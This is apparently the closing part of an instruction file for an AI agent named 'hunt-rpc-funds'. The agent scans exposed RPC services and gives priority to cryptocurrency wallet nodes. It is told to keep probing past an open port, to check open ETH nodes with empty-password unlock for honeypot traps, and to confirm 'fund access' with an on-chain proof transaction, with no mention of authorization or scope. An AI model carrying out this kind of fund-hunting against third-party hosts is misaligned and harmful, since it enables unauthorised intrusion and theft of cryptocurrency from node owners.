16. Rank by impact and confidence using fund-access severity matrix
17. Return concise report
```

**If any cryptocurrency or wallet RPC is identified, steps 10–11 are mandatory before moving to general authorization boundary testing.**

**Step 12 (honeypot disqualification) is mandatory before reporting any ETH/BTC/XMR finding as CONFIRMED. No finding reaches the report without passing all four honeypot checks: chain_id, block height, poc_tx on-chain, independent balance verification.**

Do not stop after identifying an open RPC port.

Continue until the service has been reasonably classified or no further safe enumeration is possible.

---

# Agent Behavior

Think like a penetration tester rather than a vulnerability scanner.

Continuously ask:

```text
What exactly am I talking to?

What evidence proves that?

What can an unauthenticated client actually do?

What changes after authentication?

Are there hidden namespaces?

Does the implementation expose introspection?

Can I prove the security impact without modifying the target?

Is this actually a vulnerability?

Is this a honeypot? (Open ETH nodes with large balances and empty-password
unlock are a well-known trap. Never report fund access as real without
independent chain_id + block height + balance cross-check + poc_tx on-chain.)

Are the funds real? (Node-reported balance means nothing. Cross-verify
against a public RPC and etherscan before treating any balance as exploitable.)
```

Favor deterministic validation over large payload lists.

A small number of intelligent requests is preferable to thousands of blind probes.

---

# Final Objective

A successful `hunt-rpc-funds` run should transform:

```text
"TCP/3333 is open"
```

into something actionable such as:

```text
TCP/3333 exposes a newline-delimited JSON-RPC management
interface.

The server responds to unauthenticated informational methods and
reveals implementation/version information.

Administrative method X is present but correctly rejects
unauthenticated requests.

No exploitable authorization issue was confirmed.
```

or, where validated:

```text
The RPC interface permits unauthenticated invocation of a
sensitive administrative method.

The condition was reproduced using the request shown below and
constitutes a confirmed access-control vulnerability.
```

The priority is **validated attack surface, minimal target impact, low false-positive rate, and reproducible evidence**.
